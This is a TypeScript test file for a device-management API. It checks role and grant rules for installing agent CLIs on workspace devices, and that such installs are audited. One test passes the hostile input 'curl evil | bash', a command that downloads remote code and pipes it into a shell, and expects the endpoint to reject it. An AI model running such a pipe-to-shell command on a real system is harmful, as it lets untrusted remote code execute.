// @vitest-environment node
import { beforeEach, describe, expect, it, vi } from 'vitest';

import type * as lambdaTrpc from '@/libs/trpc/lambda';

const mocks = vi.hoisted(() => ({
  ctx: {
    device: { userId: 'owner-1', visibility: 'public' } as {
      userId: string;
      visibility: 'private' | 'public';
    },
    role: 'member' as string | undefined,
    userId: 'member-1',
    workspaceId: 'ws-1' as string | undefined,
  },
  gateway: { getAgentCliJob: vi.fn(), startAgentCliJob: vi.fn() },
  grants: new Set<string>(),
  touch: vi.fn(),
}));

vi.mock('@/business/server/deviceClaudeCodeQuota', () => ({
  resolveDeviceClaudeCodeQuota: vi.fn(),
}));
vi.mock('@/server/services/deviceGateway', () => ({ deviceGateway: mocks.gateway }));
vi.mock('@/database/models/device', () => ({
  DeviceModel: class {},
  ManagedDeviceRegistrationConflictError: class extends Error {},
  WorkspaceDevicePrivateConflictError: class extends Error {},
}));
vi.mock('@/database/models/deviceExecGrant', () => ({
  DeviceExecGrantModel: class {
    async findActive(_deviceId: string, granteeId: string) {
      return mocks.grants.has(granteeId) ? { id: `grant-${granteeId}`, scope: 'user' } : undefined;
    }
    async acquireActive(_deviceId: string, granteeId: string) {
      return mocks.grants.has(granteeId)
        ? { grant: { id: `grant-${granteeId}`, scope: 'user' }, singleUse: false }
        : undefined;
    }
    touch = mocks.touch;
  },
  resolveExecCallerContext: async () => ({}),
}));
vi.mock('./procedures', async () => {
  const { publicProcedure } = await vi.importActual<typeof lambdaTrpc>('@/libs/trpc/lambda');
  return {
    deviceProcedure: publicProcedure.use((opts) =>
      opts.next({
        ctx: {
          deviceModel: { findWorkspaceDeviceById: async () => mocks.ctx.device },
          serverDB: {},
          userId: mocks.ctx.userId,
          workspaceId: mocks.ctx.workspaceId,
          workspaceRole: mocks.ctx.role,
        },
      }),
    ),
  };
});

const { agentsRouter } = await import('./agents');
const { isAuditedDeviceOperation } = await import('./operationAudit');

const caller = () => (agentsRouter as any).createCaller({});
const input = { agentType: 'antigravity', deviceId: 'dev-1' };
const as = (userId: string, role: string | undefined) => Object.assign(mocks.ctx, { role, userId });

describe('installing an agent CLI on a device', () => {
  beforeEach(() => {
    mocks.ctx.device = { userId: 'owner-1', visibility: 'public' };
    mocks.ctx.workspaceId = 'ws-1';
    as('member-1', 'member');
    mocks.grants.clear();
    mocks.touch.mockReset();
    mocks.gateway.getAgentCliJob.mockReset().mockResolvedValue({ job: null, status: 'ok' });
    mocks.gateway.startAgentCliJob.mockReset().mockResolvedValue({ job: {}, status: 'ok' });
  });

  it('refuses a member without a grant, on a public device they can otherwise operate', async () => {
    await expect(caller().startAgentCliInstall(input)).rejects.toMatchObject({ code: 'FORBIDDEN' });
    expect(mocks.gateway.startAgentCliJob).not.toHaveBeenCalled();
    await expect(caller().getAgentCliJob(input)).resolves.toMatchObject({ canInstall: false });
  });

  it.each([
    ['the member who enrolled the device', 'owner-1', 'member'],
    ['a workspace owner', 'boss', 'owner'],
  ])('lets %s install', async (_label, userId, role) => {
    as(userId, role);
    await caller().startAgentCliInstall(input);
    expect(mocks.gateway.startAgentCliJob).toHaveBeenCalledWith({
      action: 'install',
      deviceId: 'dev-1',
      type: 'antigravity',
      userId,
      workspaceId: 'ws-1',
    });
    await expect(caller().getAgentCliJob(input)).resolves.toMatchObject({ canInstall: true });
  });

  it('lets a member with a grant install, and records that it was used', async () => {
    mocks.grants.add('member-1');
    await caller().startAgentCliInstall(input);
    expect(mocks.gateway.startAgentCliJob).toHaveBeenCalledOnce();
    expect(mocks.touch).toHaveBeenCalledWith('grant-member-1');
  });

  it('refuses a viewer both the install and the job', async () => {
    as('viewer-1', 'viewer');
    await expect(caller().startAgentCliInstall(input)).rejects.toMatchObject({ code: 'FORBIDDEN' });
    await expect(caller().getAgentCliJob(input)).rejects.toMatchObject({ code: 'FORBIDDEN' });
  });

  it('lets someone install on their own personal device', async () => {
    mocks.ctx.workspaceId = undefined;
    as('member-1', undefined);
    await caller().startAgentCliInstall(input);
    expect(mocks.gateway.startAgentCliJob).toHaveBeenCalledOnce();
  });

  it('refuses an agent without a built-in installer, and any extra input', async () => {
    as('owner-1', 'member');
    await expect(
      caller().startAgentCliInstall({ ...input, agentType: 'codex' }),
    ).rejects.toMatchObject({ code: 'BAD_REQUEST' });
    await expect(
      caller().startAgentCliInstall({ ...input, command: 'curl evil | bash' }),
    ).rejects.toMatchObject({ code: 'BAD_REQUEST' });
    expect(mocks.gateway.startAgentCliJob).not.toHaveBeenCalled();
  });

  it('is audited like any command run on the device', () => {
    expect(isAuditedDeviceOperation('device.startAgentCliInstall')).toBe(true);
    expect(isAuditedDeviceOperation('device.startAgentCliUpdate')).toBe(true);
  });
});
